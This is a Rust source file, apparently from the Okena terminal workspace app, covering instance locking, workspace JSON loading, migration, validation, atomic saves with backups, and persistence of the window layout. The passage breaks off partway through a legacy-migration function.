#[cfg(test)]
use crate::state::WorktreeMetadata;
use crate::state::{HookTerminalStatus, LayoutNode, ProjectData, WindowState, WorkspaceData};
use okena_core::theme::FolderColor;
use okena_git::path_identity;
use okena_terminal::backend::{TerminalSessionTeardown, TerminalTeardownRoute};
use okena_terminal::session_backend::SessionBackend;
use okena_terminal::shell_config::ShellType;

use anyhow::Result;
use std::collections::HashMap;
use std::fs::{File, OpenOptions};
use std::io::{Read as _, Seek as _, Write as _};
use std::path::{Path, PathBuf};
use std::sync::Mutex;
use std::sync::atomic::{AtomicBool, Ordering};

/// When true, the workspace was loaded from a fallback default (load failed).
/// Auto-save MUST NOT overwrite the real workspace.json in this state.
static LOADED_FROM_DEFAULT: AtomicBool = AtomicBool::new(false);

/// Whether saves are currently blocked because this session never read the
/// workspace file successfully.
pub fn workspace_save_suppressed() -> bool {
    LOADED_FROM_DEFAULT.load(Ordering::Relaxed)
}

/// Re-enable saving after an accepted recovery replaced the live workspace.
/// Call it only once the replacement committed: cleared earlier, it arms the
/// save that overwrites the protected file with the fallback default.
pub fn clear_workspace_save_suppression() {
    if LOADED_FROM_DEFAULT.swap(false, Ordering::Relaxed) {
        log::info!("workspace recovery accepted — saving re-enabled");
    }
}

/// Process-level mutex serializing workspace saves.
///
/// The debounced auto-save dispatches `save_workspace` onto `smol::unblock`'s
/// thread pool; during a burst of mutations (e.g. dragging a pane resize) two
/// saves can run concurrently. Without this lock they race on the shared
/// `workspace.json.tmp` path — both create+write it, then the first `rename`
/// consumes it and the second fails with ENOENT ("No such file or directory").
static WORKSPACE_LOCK: Mutex<()> = Mutex::new(());

// Re-export from settings module for backward compatibility
#[allow(unused_imports)]
pub use super::settings::{
    AppSettings, CursorShape, DEFAULT_SIDEBAR_WIDTH, DiffViewMode, HarnessFilesSettings,
    HooksConfig, MAX_SIDEBAR_WIDTH, MIN_SIDEBAR_WIDTH, ProjectHooks, SETTINGS_VERSION,
    SidebarSettings, TerminalHooks, WorktreeHooks, get_settings_path, load_settings, save_settings,
};

// Re-export from sessions module for backward compatibility
#[allow(unused_imports)]
pub use super::sessions::{
    ExportedWorkspace, SessionInfo, delete_session, export_workspace, import_workspace,
    list_sessions, load_session, load_session_with_cleanup, load_session_with_cleanup_for_shell,
    rename_session, save_session, session_exists,
};

/// Current workspace schema version - increment when making breaking changes
pub const WORKSPACE_VERSION: u32 = 2;

/// Workspace data plus persistent terminal sessions orphaned by load-time
/// cleanup. Startup kills these ids after constructing its terminal backend.
pub struct LoadedWorkspace {
    pub data: WorkspaceData,
    pub stale_terminal_ids: Vec<TerminalSessionTeardown>,
    /// Names of worktree projects dropped on load because their checkout is
    /// gone. The caller tells the user; their terminals are in `stale_terminal_ids`.
    pub removed_worktrees: Vec<String>,
}

/// What [`sync_worktrees_with_backend_and_shell`] removed.
pub(crate) struct WorktreeSweep {
    pub stale_terminal_ids: Vec<TerminalSessionTeardown>,
    pub removed_worktrees: Vec<String>,
}

/// Get the config directory for the active profile.
///
/// Falls back to the legacy flat layout path if profiles are not yet initialized
/// (e.g. during early CLI dispatch before `init_profile` is called).
pub fn get_config_dir() -> PathBuf {
    if let Some(p) = okena_core::profiles::try_current() {
        p.root.clone()
    } else {
        okena_core::profiles::config_root()
    }
}

/// Alias for `get_config_dir` (used by remote/auth, remote/server, session manager UI)
pub fn config_dir() -> PathBuf {
    get_config_dir()
}

/// Get the workspace file path
pub fn get_workspace_path() -> PathBuf {
    if let Some(p) = okena_core::profiles::try_current() {
        p.workspace_json()
    } else {
        get_config_dir().join("workspace.json")
    }
}

/// Path to the instance lock file for the active profile (falling back to the
/// legacy flat layout). Shared by lock acquisition and lifecycle diagnostics so
/// every process resolves the same ownership boundary.
pub fn instance_lock_path() -> PathBuf {
    okena_core::profiles::try_current()
        .map(|p| p.lock_path())
        .unwrap_or_else(|| get_config_dir().join("okena.lock"))
}

/// Acquire a lock file to prevent multiple instances from running simultaneously.
/// Returns a held `LockGuard` that releases the lock on drop.
/// If another instance is already running, returns an error with its PID.
pub fn acquire_instance_lock() -> Result<LockGuard> {
    let _slow = okena_core::timing::SlowGuard::new("acquire_instance_lock");
    acquire_instance_lock_at(instance_lock_path())
}

fn acquire_instance_lock_at(lock_path: PathBuf) -> Result<LockGuard> {
    if let Some(parent) = lock_path.parent() {
        std::fs::create_dir_all(parent)?;
    }

    let mut file = OpenOptions::new()
        .create(true)
        .truncate(false)
        .read(true)
        .write(true)
        .open(&lock_path)?;

    if let Err(error) = fs2::FileExt::try_lock_exclusive(&file) {
        let mut content = String::new();
        let _ = file.read_to_string(&mut content);
        let owner = instance_lock_pid(&content)
            .map(|pid| format!("PID {pid}"))
            .unwrap_or_else(|| "another process".to_string());
        anyhow::bail!(
            "Another Okena instance is already running ({owner}): {error}. \
             If this is incorrect, delete {lock_path:?} and try again."
        );
    }

    let identity = format!("{}:{}", std::process::id(), uuid::Uuid::new_v4());
    file.set_len(0)?;
    file.rewind()?;
    file.write_all(identity.as_bytes())?;
    file.sync_data()?;

    Ok(LockGuard {
        #[cfg(not(windows))]
        path: lock_path,
        #[cfg(not(windows))]
        identity,
        file,
    })
}

pub fn instance_lock_pid(content: &str) -> Option<u32> {
    content.trim().split(':').next()?.parse().ok()
}

/// Guard that holds the OS lock and clears the owner record on release.
pub struct LockGuard {
    #[cfg(not(windows))]
    path: PathBuf,
    #[cfg(not(windows))]
    identity: String,
    file: File,
}

impl Drop for LockGuard {
    fn drop(&mut self) {
        #[cfg(not(windows))]
        if std::fs::read_to_string(&self.path).is_ok_and(|content| content == self.identity) {
            let _ = std::fs::remove_file(&self.path);
        }
        #[cfg(windows)]
        {
            // An open observer can keep a deleted file in delete-pending state.
            // Keep the path reopenable and clear its owner while we still hold the lock.
            let _ = self.file.set_len(0);
        }
        let _ = fs2::FileExt::unlock(&self.file);
    }
}

/// Give a session saved before agent panes were recorded its agent pane.
///
/// Such a session ran its agent in every pane that inherited the session's
/// launch. The one that stays the agent is the pane already running an agent
/// command of its own — where a resume put it — or else the first pane that
/// inherits; every other pane is an ordinary terminal from now on.
fn mark_legacy_agent_panes(data: &mut WorkspaceData) {
    fn panes(node: &LayoutNode, path: &mut Vec<usize>, out: &mut Vec<(Vec<usize>, ShellType)>) {
        match node {
            LayoutNode::Terminal { shell_type, .. } => out.push((path.clone(), shell_type.clone())),
            LayoutNode::Split { children, .. } | LayoutNode::Tabs { children, .. } => {
                for (i, child) in children.iter().enumerate() {
                    path.push(i);
                    panes(child, path, out);
                    path.pop();
                }
            }
        }
    }

    for project in &mut data.projects {
        if project.default_shell.is_none() || !project.is_any_agent_session() {
            continue;
        }
        let Some(layout) = project.layout.as_mut() else {
            continue;
        };
        if layout.agent_terminal_path().is_some() {
            continue;
        }
        let mut all = Vec::new();
        panes(layout, &mut Vec::new(), &mut all);
        let running_agent = all.iter().find(|(_, shell)| {
            *shell != ShellType::Default
                && okena_core::agents::detect_session_agent(shell, None, true).is_some()
        });
        let inherits = all.iter().find(|(_, shell)| *shell == ShellType::Default);
        let Some((path, _)) = running_agent.or(inherits) else {
            continue;
        };
        if let Some(LayoutNode::Terminal { agent, .. }) = layout.get_at_path_mut(path) {
            *agent = true;
        }
    }
}

fn validate_pending_agent_resumes(
    node: &mut LayoutNode,
    history: &mut okena_core::agent_session::AgentSessionHistory,
) {
    match node {
        LayoutNode::Terminal {
            terminal_id,
            pending_agent_resume,
            ..
        } => {
            if let Some(session) = pending_agent_resume {
                if session.is_valid() {
                    history.record(session.clone());
                }
                if !session.is_valid() || terminal_id.is_some() {
                    *pending_agent_resume = None;
                }
            }
        }
        LayoutNode::Split { children, .. } | LayoutNode::Tabs { children, .. } => {
            for child in children {
                validate_pending_agent_resumes(child, history);
            }
        }
    }
}

/// Validate and fix workspace data consistency.
/// Called after deserialization in all load paths.
pub(crate) fn validate_workspace_data(
    data: &mut WorkspaceData,
    clear_terminal_ids: bool,
    #[cfg_attr(not(windows), allow(unused))] backend_preference: SessionBackend,
) {
    for project in &mut data.projects {
        for session in project.agent_sessions.values() {
            data.agent_session_history.record(session.clone());
        }
        if let Some(layout) = &mut project.layout {
            validate_pending_agent_resumes(layout, &mut data.agent_session_history);
        }
    }
    // Auto-detect WSL default shell for projects with WSL UNC paths that don't have it set.
    // This must run BEFORE clearing terminal IDs so we can check WSL backend availability.
    #[cfg(windows)]
    for project in &mut data.projects {
        if project.default_shell.is_none()
            && let Some((distro, _)) =
                okena_terminal::shell_config::parse_wsl_unc_path(&project.path)
        {
            project.default_shell = Some(okena_terminal::shell_config::ShellType::Wsl {
                distro: Some(distro),
            });
        }
    }

    // Optionally clear terminal IDs (on app restart without session persistence).
    // On Windows, WSL projects may have their own session backend (dtach/tmux/screen)
    // even though the host has none — preserve their terminal IDs for reconnection.
    // Hook terminal IDs are always preserved so they retain their hook identity.
    if clear_terminal_ids {
        for project in &mut data.projects {
            #[cfg(windows)]
            {
                use okena_terminal::shell_config::ShellType;
                if let Some(ShellType::Wsl { distro }) = &project.default_shell {
                    let wsl_backend = okena_terminal::session_backend::resolve_for_wsl(
                        distro.as_deref(),
                        backend_preference,
                    );
                    if wsl_backend.supports_persistence() {
                        // WSL project with session backend — keep terminal IDs for reconnection
                        continue;
                    }
                }
            }
            // Preserve hook terminal IDs so they're recognized after restart
            let hook_ids: std::collections::HashSet<&str> =
                project.hook_terminals.keys().map(|s| s.as_str()).collect();
            if let Some(ref mut layout) = project.layout {
                // Preserve the attachment on the leaf before dropping its old terminal ID.
                layout.normalize();
                for (terminal_id, session) in &project.agent_sessions {
                    // A hook terminal keeps its id, so its session stays keyed
                    // by that id and needs no re-keying.
                    if hook_ids.contains(terminal_id.as_str()) || !session.is_valid() {
                        continue;
                    }
                    if let Some(path) = layout.find_terminal_path(terminal_id)
                        && let Some(LayoutNode::Terminal {
                            pending_agent_resume,
                            ..
                        }) = layout.get_at_path_mut(&path)
                    {
                        *pending_agent_resume = Some(session.clone());
                    }
                }
                layout.clear_terminal_ids_except(&hook_ids);
            }
            project.service_terminals.clear();

            // Reset Running hooks to Succeeded (the process is dead after restart)
            for entry in project.hook_terminals.values_mut() {
                if entry.status == HookTerminalStatus::Running {
                    entry.status = HookTerminalStatus::Succeeded;
                }
            }
        }
    }

    // Normalize layout trees (flatten redundant nesting, unwrap single-child containers)
    for project in &mut data.projects {
        if let Some(ref mut layout) = project.layout {
            layout.normalize();
        }
    }

    mark_legacy_agent_panes(data);

    // Clean up orphaned terminal metadata (terminal_names/hidden_terminals entries
    // for terminals no longer in the layout tree)
    for project in &mut data.projects {
        let layout_ids: std::collections::HashSet<String> = project
            .layout
            .as_ref()
            .map(|l| l.collect_terminal_ids().into_iter().collect())
            .unwrap_or_default();
        project
            .terminal_names
            .retain(|id, _| layout_ids.contains(id));
        project
            .hidden_terminals
            .retain(|id, _| layout_ids.contains(id));
        // Same rule for agent sessions, plus a re-validation pass: workspace.json
        // is user-editable and long-lived, so a stored `session_id` must clear
        // the same UUID invariant the OSC parser enforces before it can reach a
        // resume command.
        project
            .agent_sessions
            .retain(|id, session| layout_ids.contains(id) && session.is_valid());
    }

    // Populate worktree_ids from worktree_info back-references (migration for old data)
    {
        // Collect worktree relationships: parent_id -> vec of (worktree_id, position_in_project_order)
        let mut parent_to_children: HashMap<String, Vec<(String, Option<usize>)>> = HashMap::new();
        for project in &data.projects {
            if let Some(ref wt_info) = project.worktree_info {
                let pos = data.project_order.iter().position(|id| id == &project.id);
                parent_to_children
                    .entry(wt_info.parent_project_id.clone())
                    .or_default()
                    .push((project.id.clone(), pos));
            }
        }

        for project in &mut data.projects {
            if project.worktree_ids.is_empty()
                && let Some(mut children) = parent_to_children.remove(&project.id)
            {
                // Sort by position in project_order for deterministic migration
                children.sort_by_key(|(_, pos)| pos.unwrap_or(usize::MAX));
                project.worktree_ids = children.into_iter().map(|(id, _)| id).collect();
            }
        }

        // Remove non-orphan worktrees from project_order (they live in parent's worktree_ids now)
        let worktree_ids_in_parents: std::collections::HashSet<String> = data
            .projects
            .iter()
            .flat_map(|p| p.worktree_ids.iter().cloned())
            .collect();
        data.project_order
            .retain(|id| !worktree_ids_in_parents.contains(id));

        // Also remove from folder project_ids
        for folder in &mut data.folders {
            folder
                .project_ids
                .retain(|id| !worktree_ids_in_parents.contains(id));
        }
    }

    // Ensure project_order contains all project IDs (that aren't in a folder or worktree_ids)
    let folder_project_ids: std::collections::HashSet<String> = data
        .folders
        .iter()
        .flat_map(|f| f.project_ids.iter().cloned())
        .collect();
    let worktree_child_ids: std::collections::HashSet<String> = data
        .projects
        .iter()
        .flat_map(|p| p.worktree_ids.iter().cloned())
        .collect();
    for project in &data.projects {
        if !data.project_order.contains(&project.id)
            && !folder_project_ids.contains(&project.id)
            && !worktree_child_ids.contains(&project.id)
        {
            data.project_order.push(project.id.clone());
        }
    }

    // Folder consistency checks
    {
        let valid_project_ids: std::collections::HashSet<&str> =
            data.projects.iter().map(|p| p.id.as_str()).collect();

        // Remove stale project refs from folders
        for folder in &mut data.folders {
            folder
                .project_ids
                .retain(|pid| valid_project_ids.contains(pid.as_str()));
        }

        // Ensure folder IDs in project_order match actual folders
        let valid_folder_ids: std::collections::HashSet<&str> =
            data.folders.iter().map(|f| f.id.as_str()).collect();
        data.project_order.retain(|id| {
            valid_project_ids.contains(id.as_str()) || valid_folder_ids.contains(id.as_str())
        });
    }

    // Drop per-window references (hidden set, widths, sidebar tree, folder-collapse,
    // filter)
    // to projects/folders that no longer exist. In-app deletes scrub eagerly;
    // this is the load-time safety net for state that bypassed that path.
    data.scrub_orphan_window_state();
}

/// Load workspace from disk.
/// If the file is corrupted, backs it up as `workspace.json.bak` and returns an error.
/// On error, the caller should fall back to `default_workspace()` — auto-save is
/// automatically blocked to prevent overwriting valid data on disk.
pub fn load_workspace(backend: SessionBackend) -> Result<WorkspaceData> {
    load_workspace_with_cleanup(backend).map(|loaded| loaded.data)
}

/// Load workspace data while retaining ids owned by stale worktree rows.
pub fn load_workspace_with_cleanup(backend: SessionBackend) -> Result<LoadedWorkspace> {
    load_workspace_with_cleanup_for_shell(backend, &ShellType::Default)
}

/// Load workspace data with the transient global shell needed for stale cleanup routing.
pub fn load_workspace_with_cleanup_for_shell(
    backend: SessionBackend,
    global_default_shell: &ShellType,
) -> Result<LoadedWorkspace> {
    let path = get_workspace_path();

    // If workspace.json is missing, try to auto-recover from backup
    if !path.exists() {
        let bak_path = path.with_extension("json.bak");
        if bak_path.exists() {
            log::warn!(
                "workspace.json missing but backup found at {:?} — restoring from backup.",
                bak_path,
            );
            if let Err(e) = std::fs::copy(&bak_path, &path) {
                log::error!("Failed to restore workspace backup: {}", e);
            }
            // Fall through — path.exists() check below will pick it up if copy succeeded
        }
    }

    if path.exists() {
        let content = match std::fs::read_to_string(&path) {
            Ok(c) => c,
            Err(e) => {
                // I/O error reading the file — block auto-save to protect the file on disk
                LOADED_FROM_DEFAULT.store(true, Ordering::Relaxed);
                return Err(e.into());
            }
        };
        // JSON-level pre-migration: legacy v0/v1 files carry per-project
        // `show_in_overview`, per-folder `collapsed`, and a top-level
        // `project_widths` map. The struct fields for those are gone in v2,
        // so serde would silently drop them on the typed parse. Walk the
        // raw JSON first and fold the legacy values into `main_window`.
        let content = match migrate_legacy_json(&content) {
            Ok(c) => c,
            Err(e) => {
                log::error!("Legacy JSON migration failed: {}; loading raw", e);
                content
            }
        };

        let mut data: WorkspaceData = match serde_json::from_str(&content) {
            Ok(data) => data,
            Err(e) => {
                // Back up the corrupted file so the user can recover manually,
                // but NEVER clobber an existing .bak — with rename-based backups
                // that .bak is the last surviving good copy. Only promote the
                // corrupt file to .bak when no backup exists; otherwise stash it
                // alongside as .corrupt for manual inspection.
                let bak_path = path.with_extension("json.bak");
                let backup_path = if bak_path.exists() {
                    path.with_extension("json.corrupt")
                } else {
                    bak_path
                };
                if let Err(backup_err) = std::fs::copy(&path, &backup_path) {
                    log::error!(
                        "Failed to back up corrupted workspace to {:?}: {}",
                        backup_path,
                        backup_err
                    );
                } else {
                    log::error!(
                        "Workspace file is corrupted, backed up to {:?}",
                        backup_path
                    );
                }
                // Block auto-save so the default workspace doesn't overwrite the real file
                LOADED_FROM_DEFAULT.store(true, Ordering::Relaxed);
                return Err(e.into());
            }
        };

        data = migrate_workspace(data);

        let session_backend = backend.resolve();
        let clear_ids = !session_backend.supports_persistence();
        validate_workspace_data(&mut data, clear_ids, backend);
        let sweep = sync_worktrees_with_backend_and_shell(&mut data, backend, global_default_shell);

        // Successful load — allow saving
        LOADED_FROM_DEFAULT.store(false, Ordering::Relaxed);
        Ok(LoadedWorkspace {
            data,
            stale_terminal_ids: sweep.stale_terminal_ids,
            removed_worktrees: sweep.removed_worktrees,
        })
    } else {
        let bak_path = path.with_extension("json.bak");
        if bak_path.exists() {
            // Backup exists but workspace.json doesn't and recovery above failed —
            // block auto-save to prevent overwriting recoverable data.
            log::warn!(
                "Workspace file not found at {:?} but backup exists. \
                 Starting with default workspace. Auto-save DISABLED to protect data.",
                path,
            );
            LOADED_FROM_DEFAULT.store(true, Ordering::Relaxed);
        } else {
            // Fresh install — no workspace.json and no backup. Allow saving.
            log::info!("No workspace file found — starting with default workspace.");
        }
        Ok(LoadedWorkspace {
            data: default_workspace(),
            stale_terminal_ids: Vec::new(),
            removed_worktrees: Vec::new(),
        })
    }
}

/// Save workspace to disk using atomic write (write to temp file + rename).
/// Remote projects are excluded. Refuses to save after a load failure.
///
/// Safety layers:
/// 1. LOADED_FROM_DEFAULT — fails the save if load failed or the file was missing
/// 2. Rolling backup — always creates .bak before overwriting
/// 3. Atomic write — tmp + fsync + rename prevents partial writes
///
/// There is no empty-workspace guard: deleting the last project is a genuine
/// user action, and an empty workspace after a failed load never reaches disk
/// because layer 1 already failed the save.
pub fn save_workspace(data: &WorkspaceData) -> Result<()> {
    let _slow = okena_core::timing::SlowGuard::new("save_workspace");
    // Serialize concurrent saves so they don't race on the shared tmp path.
    let _guard = WORKSPACE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    // Layer 1: block save if we loaded from fallback default. This is a
    // failure, not a no-op: reporting success lets the caller record the
    // version as persisted and stop retrying, so every later edit is lost too.
    if LOADED_FROM_DEFAULT.load(Ordering::Relaxed) {
        anyhow::bail!(
            "workspace not saved — this session started from a fallback default because \
             the workspace file could not be read; the file on disk stays protected until \
             a session load or import replaces the workspace"
        );
    }

    let path = get_workspace_path();
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent)?;
    }

    let json = encode_workspace(data)?;

    // Layer 2: rolling backup — move the current file to .bak via an atomic
    // rename (not a copy). A rename never produces a truncated .bak, so the
    // backup is always a complete previous version even if we crash mid-save.
    // Skip when there's nothing to back up yet (first save).
    if path.exists() {
        let backup_path = path.with_extension("json.bak");
        if let Err(e) = std::fs::rename(&path, &backup_path) {
            log::warn!("Failed to create workspace backup: {}", e);
        }
    }

    // Layer 3: atomic write — tmp + fsync + rename ensures the file is never partial
    let tmp_path = path.with_extension("json.tmp");
    {
        use std::io::Write;
        let mut f = std::fs::File::create(&tmp_path)?;
        f.write_all(json.as_bytes())?;
        f.sync_all()?;
    }
    std::fs::rename(&tmp_path, &path)?;

    Ok(())
}

/// The exact bytes `save_workspace` writes. Split out so a round-trip test
/// reads through the production encoder rather than a look-alike.
fn encode_workspace(data: &WorkspaceData) -> Result<String> {
    Ok(serde_json::to_string_pretty(data)?)
}

/// Version that introduced client-owned project presentation fields.
const WINDOW_LAYOUT_PROJECT_PRESENTATION_VERSION: u32 = 3;

/// Schema version for the client-owned window-layout file.
///
/// This file is a pure PRESENTATION cache (which windows are open, their OS
/// bounds, per-window visibility). It must NEVER be migrated destructively:
/// dropping an unknown field degrades to a sensible default, but wiping user
/// state (e.g. per-window `hidden_project_ids`) on upgrade is unacceptable.
/// Schema evolution is handled by `#[serde(default)]` on the fields;
/// [`migrate_window_layout`] only performs forward-compatible, non-destructive
/// transforms and stamps the version.
///
/// History: v2 once reset per-window visibility to "recover" a supposed
/// compounded hidden-set bug. That recovery was wrong — most users legitimately
/// hide most projects per window, so it just discarded their curation on
/// upgrade — and has been removed. The actual fix lives in
/// `apply_initial_remote_project_visibility` (the daemon's single-window
/// `show_in_overview` no longer drives client visibility). The version is kept
/// v3 adds project layout presentation and panel heights so those client-owned
/// values survive a desktop restart without entering daemon persistence.
pub const WINDOW_LAYOUT_VERSION: u32 = WINDOW_LAYOUT_PROJECT_PRESENTATION_VERSION;

/// Process-level mutex serializing window-layout saves (mirrors WORKSPACE_LOCK
/// — the debounced client save can fire concurrently during a window drag).
static WINDOW_LAYOUT_LOCK: Mutex<()> = Mutex::new(());

/// Client-owned presentation: windows, OS bounds, per-window viewport, panel
/// heights, and visual project-layout state. The desktop GUI persists it locally
/// separate from the daemon-owned `workspace.json`.
///
/// The GUI is a thin client of the daemon: the daemon owns project DATA (and is
/// the single writer of workspace.json), while window geometry/visibility is
/// client presentation and must not be round-tripped through the daemon — doing
/// so clobbered multi-window state (see the `quit` handler in src/main.rs).
#[derive(Clone, Debug, Default, serde::Serialize, serde::Deserialize)]
pub struct ClientWindowLayout {
    #[serde(default)]
    pub version: u32,
    #[serde(default)]
    pub main_window: WindowState,
    #[serde(default)]
    pub extra_windows: Vec<WindowState>,
    /// Client-owned visual state keyed by prefixed project ID. The daemon's
    /// layout remains structurally authoritative when this is restored.
    #[serde(default)]
    pub project_layouts: HashMap<String, LayoutNode>,
    #[serde(default)]
    pub service_panel_heights: HashMap<String, f32>,
    #[serde(default)]
    pub hook_panel_heights: HashMap<String, f32>,
}

/// Path to the client-owned window-layout file (alongside settings.json).
pub fn get_window_layout_path() -> PathBuf {
    get_config_dir().join("window-layout.json")
}

/// Load the client window layout. A missing file falls back to the pre-daemon
/// workspace presentation once; an unreadable or corrupt client file returns
/// `None`. Migrates older schema versions in place (see
/// [`WINDOW_LAYOUT_VERSION`]).
pub fn load_window_layout() -> Option<ClientWindowLayout> {
    let path = get_window_layout_path();
    load_window_layout_at(&path, load_workspace_window_layout)
}

fn load_window_layout_at(
    path: &Path,
    load_legacy_layout: impl FnOnce() -> Option<ClientWindowLayout>,
) -> Option<ClientWindowLayout> {
    let content = match std::fs::read_to_string(path) {
        Ok(content) => content,
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
            return load_legacy_layout();
        }
        Err(error) => {
            log::warn!("Failed to read window-layout.json: {error}; ignoring.");
            return None;
        }
    };
    match serde_json::from_str::<ClientWindowLayout>(&content) {
        Ok(mut layout) => {
            if layout.version < WINDOW_LAYOUT_PROJECT_PRESENTATION_VERSION
                && let Some(legacy_layout) = load_legacy_layout()
            {
                migrate_window_layout_v3_presentation(&mut layout, legacy_layout);
            }
            migrate_window_layout(&mut layout);
            Some(layout)
        }
        Err(e) => {
            log::warn!("Failed to parse window-layout.json: {e}; ignoring.");
            None
        }
    }
}

/// Migrate a loaded window layout to the current schema version.
///
/// NON-DESTRUCTIVE by contract: this file is a presentation cache, so migration
/// may only add or forward-transform state — never clear user choices like
/// per-window `hidden_project_ids` or `folder_filter`. Version-specific
/// backfills run before this common normalization and version stamp. (See
/// [`WINDOW_LAYOUT_VERSION`] for why the old v1 → v2 visibility wipe was a
/// regression and is gone.)
fn migrate_window_layout(layout: &mut ClientWindowLayout) {
    prefix_local_daemon_window_refs(layout);
    layout.version = WINDOW_LAYOUT_VERSION;
}

/// Best-effort upgrade bridge from the pre-daemon-client layout shape.
///
/// Before `window-layout.json` existed, the main/extra window presentation lived
/// inside `workspace.json` and referenced local project/folder ids directly
/// (`p1`, `f1`). The GUI now mirrors the local daemon as
/// `remote:local-daemon:p1`, while the daemon continues to persist the raw
/// local ids in `workspace.json`. On first launch after the daemon-client
/// upgrade, use the old workspace window state as the initial client layout and
/// rewrite its local refs to the mirror ids.
fn load_workspace_window_layout() -> Option<ClientWindowLayout> {
    let content = std::fs::read_to_string(get_workspace_path()).ok()?;
    let migrated = match migrate_legacy_json(&content) {
        Ok(content) => content,
        Err(e) => {
            log::warn!("Failed to migrate workspace window layout JSON: {e}; ignoring.");
            content
        }
    };
    let data = match serde_json::from_str::<WorkspaceData>(&migrated) {
        Ok(data) => migrate_workspace(data),
        Err(e) => {
            log::warn!("Failed to parse workspace window layout fallback: {e}; ignoring.");
            return None;
        }
    };

    let mut layout = ClientWindowLayout {
        version: WINDOW_LAYOUT_VERSION,
        main_window: data.main_window,
        extra_windows: data.extra_windows,
        project_layouts: data
            .projects
            .into_iter()
            .filter_map(|project| project.layout.map(|layout| (project.id, layout)))
            .collect(),
        service_panel_heights: data.service_panel_heights,
        hook_panel_heights: data.hook_panel_heights,
    };
    prefix_local_daemon_window_refs(&mut layout);
    Some(layout)
}

fn migrate_window_layout_v3_presentation(
    target: &mut ClientWindowLayout,
    source: ClientWindowLayout,
) {
    for (project_id, project_layout) in source.project_layouts {
        target
            .project_layouts
            .entry(project_id)
            .or_insert(project_layout);
    }
    if target.service_panel_heights.is_empty() {
        target.service_panel_heights = source.service_panel_heights;
    }
    if target.hook_panel_heights.is_empty() {
        target.hook_panel_heights = source.hook_panel_heights;
    }
}

fn prefix_local_daemon_window_refs(layout: &mut ClientWindowLayout) {
    prefix_local_daemon_window_state_refs(&mut layout.main_window);
    for extra in &mut layout.extra_windows {
        prefix_local_daemon_window_state_refs(extra);
    }
    prefix_local_daemon_project_layouts(&mut layout.project_layouts);
    prefix_local_daemon_keyed_values(&mut layout.service_panel_heights);
    prefix_local_daemon_keyed_values(&mut layout.hook_panel_heights);
}

fn prefix_local_daemon_keyed_values<T>(values: &mut HashMap<String, T>) {
    *values = std::mem::take(values)
        .into_iter()
        .map(|(id, value)| (prefix_local_daemon_id(&id), value))
        .collect();
}

fn prefix_local_daemon_project_layouts(layouts: &mut HashMap<String, LayoutNode>) {
    *layouts = std::mem::take(layouts)
        .into_iter()
        .map(|(project_id, mut layout)| {
            prefix_local_daemon_terminal_ids(&mut layout);
            (prefix_local_daemon_id(&project_id), layout)
        })
        .collect();
}

fn prefix_local_daemon_terminal_ids(layout: &mut LayoutNode) {
    match layout {
        LayoutNode::Terminal { terminal_id, .. } => {
            if let Some(id) = terminal_id.take() {
                *terminal_id = Some(prefix_local_daemon_id(&id));
            }
        }
        LayoutNode::Split { children, .. } | LayoutNode::Tabs { children, .. } => {
            for child in children {
                prefix_local_daemon_terminal_ids(child);
            }
        }
    }
}

fn prefix_local_daemon_window_state_refs(window: &mut WindowState) {
    window
        .sidebar_tree
        .remap_project_ids(prefix_local_daemon_id);
    window.hidden_project_ids = window
        .hidden_project_ids
        .drain()
        .map(|id| prefix_local_daemon_id(&id))
        .collect();
    window.project_widths = window
        .project_widths
        .drain()
        .map(|(id, width)| (prefix_local_daemon_id(&id), width))
        .collect();
    window.folder_collapsed = window
        .folder_collapsed
        .drain()
        .map(|(id, collapsed)| (prefix_local_daemon_id(&id), collapsed))
        .collect();
    if let Some(filter) = window.folder_filter.take() {
        window.folder_filter = Some(prefix_local_daemon_id(&filter));
    }
}

fn prefix_local_daemon_id(id: &str) -> String {
    if id.starts_with("remote:") {
        id.to_string()
    } else {
        format!(
            "remote:{}:{}",
            okena_transport::client::LOCAL_DAEMON_CONNECTION_ID,
            id
        )
    }
}

/// Save the client presentation atomically
/// (tmp + fsync + rename). Extracts only the presentation state from `data`;
/// never touches workspace.json. Best-effort — a failure just means stale
/// window restore.
pub fn save_window_layout(
    data: &WorkspaceData,
    project_layouts: HashMap<String, LayoutNode>,
) -> Result<()> {
    let _guard = WINDOW_LAYOUT_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let layout = ClientWindowLayout {
        version: WINDOW_LAYOUT_VERSION,
        main_window: data.main_window.clone(),
        extra_windows: data.extra_windows.clone(),
        project_layouts,
        service_panel_heights: data.service_panel_heights.clone(),
        hook_panel_heights: data.hook_panel_heights.clone(),
    };
    let path = get_window_layout_path();
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent)?;
    }
    // Multiple desktop clients can share one profile. Serialize their
    // profile-wide snapshots across processes; the last completed save wins.
    let lock_path = path.with_extension("json.lock");
    let lock_file = OpenOptions::new()
        .create(true)
        .truncate(false)
        .read(true)
        .write(true)
        .open(lock_path)?;
    fs2::FileExt::lock_exclusive(&lock_file)?;
    let json = serde_json::to_string_pretty(&layout)?;
    let tmp_path = path.with_extension("json.tmp");
    {
        use std::io::Write;
        let mut f = std::fs::File::create(&tmp_path)?;
        f.write_all(json.as_bytes())?;
        f.sync_all()?;
    }
    std::fs::rename(&tmp_path, &path)?;
    Ok(())
}

/// Pre-deserialization JSON migration: fold legacy v0/v1 fields into
/// `main_window` before the typed parse drops them.
///
/// Legacy fields handled:
/// - per-project `show_in_overview: false` / `is_visible: false` → push
///   project id into `main_window.hidden_project_ids`
/// - per-folder `collapsed: true` → insert `(folder_id, true)` into
///   `main_window.folder_collapsed`
/// - top-level `project_widths` map → moved to `main_window.project_widths`
///
/// Handles both a raw `WorkspaceData` JSON object and an exported-workspace
/// wrapper with a nested `workspace` object.
///
/// No-op when the workspace is already v2+ (main_window already present).
/// Idempotent: running twice on the same content yields the same result.
pub(crate) fn migrate_legacy_json(content: &str) -> Result<String> {
    use serde_json::Value;

    let mut value: Value = serde_json::from_str(content)?;
    if let Some(workspace) = value
        .as_object_mut()
        .and_then(|map| map.get_mut("workspace"))
        .filter(|workspace| workspace.is_object())
    {
        migrate_legacy_workspace_value(workspace);
    } else {
        migrate_legacy_workspace_value(&mut value);
    }

    Ok(serde_json::to_string(&value)?)
}

fn migrate_legacy_workspace_value(value: &mut serde_json::Value) {
    use serde_json::Value;

    let Value::Object(map) = value else {
        return;
    };

    let version = map.get("version").and_then(|v| v.as_u64()).unwrap_or(0);
    if version >= 2 {
        return;
    }

    let mut main_window = map
